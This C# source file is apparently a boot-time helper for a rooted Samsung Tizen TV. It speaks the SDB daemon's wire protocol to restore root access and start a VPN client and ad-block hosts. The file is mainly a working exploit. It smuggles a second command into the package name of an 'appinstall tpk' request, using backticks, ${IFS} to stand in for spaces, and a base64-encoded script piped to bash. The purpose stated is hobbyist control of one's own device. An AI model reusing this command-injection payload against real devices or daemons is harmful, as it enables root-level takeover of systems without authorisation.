using System;
using System.IO;
using System.Net.Sockets;
using System.Text;
using System.Threading;

// Runs as a Tizen user unit at boot. Injects a command into the local SDB
// daemon (which restores root via the archive-root package) so the TV comes
// up with the VPN client and ad-block hosts without any PC on the network.
internal static class SamXrayBoot
{
    private const int Port = 26101;
    private const int HeaderSize = 24;
    private const uint CmdCnxn = 0x4e584e43;
    private const uint CmdOpen = 0x4e45504f;
    private const uint CmdClse = 0x45534c43;
    private const string Dir = "/opt/usr/home/owner/share/samxraytv";
    private const string Launcher = Dir + "/aroot/sdb_launch.sh";
    private const string LogPath = Dir + "/boot.log";

    // TV address used both for the vconftool developer IP key and the local
    // SDB connection. Override with the first argument or SAMXRAYTV_TV_IP.
    private static string Host = "127.0.0.1";

    private sealed class Frame
    {
        public uint Cmd;
        public byte[] Data;
    }

    private static int Main(string[] args)
    {
        string fromEnv = Environment.GetEnvironmentVariable("SAMXRAYTV_TV_IP");
        if (args.Length > 0 && args[0].Trim().Length > 0)
        {
            Host = args[0].Trim();
        }
        else if (!string.IsNullOrEmpty(fromEnv) && fromEnv.Trim().Length > 0)
        {
            Host = fromEnv.Trim();
        }

        for (int attempt = 0; attempt < 60; attempt++)
        {
            SetKey();
            try
            {
                RunOnce();
                Log("ok attempt=" + attempt);
                return 0;
            }
            catch (Exception error)
            {
                Log("attempt=" + attempt + " " + error.GetType().Name + ": " + error.Message);
                Thread.Sleep(2000);
            }
        }
        return 1;
    }

    private static void SetKey()
    {
        try
        {
            var psi = new System.Diagnostics.ProcessStartInfo("/usr/bin/vconftool",
                "set -f -t string db/sdk/develop/ip " + Host);
            psi.UseShellExecute = false;
            psi.RedirectStandardOutput = true;
            psi.RedirectStandardError = true;
            using (var pr = System.Diagnostics.Process.Start(psi))
            {
                pr.WaitForExit(3000);
            }
        }
        catch (Exception)
        {
        }
    }

    private static void RunOnce()
    {
        using (var client = new TcpClient())
        {
            IAsyncResult ar = client.BeginConnect(Host, Port, null, null);
            if (!ar.AsyncWaitHandle.WaitOne(3000))
            {
                throw new TimeoutException("connect timeout");
            }
            client.EndConnect(ar);
            client.ReceiveTimeout = 25000;
            client.SendTimeout = 10000;
            using (NetworkStream stream = client.GetStream())
            {
                Send(stream, CmdCnxn, 0x00100000, 0x00040000,
                    Encoding.ASCII.GetBytes("host::\0"));
                Frame cnxn = Receive(stream);
                if (cnxn == null || cnxn.Cmd != CmdCnxn)
                {
                    throw new IOException("no CNXN reply");
                }
                string token = Guid.NewGuid().ToString("N").Substring(0, 16);
                string script = "/bin/mkdir /tmp/s-" + token + " 2>/dev/null&&{ . " + Launcher + ";}";
                string encoded = Convert.ToBase64String(Encoding.UTF8.GetBytes(script));
                string inject = "new2.tpk`printf${IFS}%s${IFS}" + encoded + "|base64${IFS}-d|bash`.tpk";
                byte[] payload = Encoding.UTF8.GetBytes("shell:0 appinstall tpk " + inject + "\0");
                Send(stream, CmdOpen, 1, 0, payload);
                while (true)
                {
                    Frame frame = Receive(stream);
                    if (frame == null || frame.Cmd == CmdClse)
                    {
                        break;
                    }
                }
                Log("sent token=" + token + " bytes=" + payload.Length);
            }
        }
    }

    private static void Send(NetworkStream stream, uint cmd, uint arg0, uint arg1, byte[] data)
    {
        uint checksum = 0;
        for (int i = 0; i < data.Length; i++)
        {
            checksum = (checksum + data[i]) & 0xffffffffu;
        }
        byte[] header = new byte[HeaderSize];
        PutU32(header, 0, cmd);
        PutU32(header, 4, arg0);
        PutU32(header, 8, arg1);
        PutU32(header, 12, (uint)data.Length);
        PutU32(header, 16, checksum);
        PutU32(header, 20, cmd ^ 0xffffffffu);
        stream.Write(header, 0, header.Length);
        if (data.Length > 0)
        {
            stream.Write(data, 0, data.Length);
        }
        stream.Flush();
    }

    private static Frame Receive(NetworkStream stream)
    {
        byte[] header = ReadExact(stream, HeaderSize);
        if (header == null)
        {
            return null;
        }
        uint cmd = GetU32(header, 0);
        uint length = GetU32(header, 12);
        if (length > (1u << 20))
        {
            throw new IOException("frame too large: " + length);
        }
        byte[] data = length == 0 ? new byte[0] : ReadExact(stream, (int)length);
        if (data == null)
        {
            throw new IOException("truncated frame");
        }
        return new Frame { Cmd = cmd, Data = data };
    }

    private static byte[] ReadExact(NetworkStream stream, int count)
    {
        byte[] buffer = new byte[count];
        int offset = 0;
        while (offset < count)
        {
            int got = stream.Read(buffer, offset, count - offset);
            if (got <= 0)
            {
                if (offset == 0)
                {
                    return null;
                }
                throw new IOException("short read");
            }
            offset += got;
        }
        return buffer;
    }

    private static void PutU32(byte[] buffer, int offset, uint value)
    {
        buffer[offset] = (byte)value;
        buffer[offset + 1] = (byte)(value >> 8);
        buffer[offset + 2] = (byte)(value >> 16);
        buffer[offset + 3] = (byte)(value >> 24);
    }

    private static uint GetU32(byte[] buffer, int offset)
    {
        return (uint)(buffer[offset] | (buffer[offset + 1] << 8)
            | (buffer[offset + 2] << 16) | (buffer[offset + 3] << 24));
    }

    private static void Log(string message)
    {
        try
        {
            File.AppendAllText(LogPath,
                DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss") + " " + message + "\n");
        }
        catch (Exception)
        {
        }
    }
}
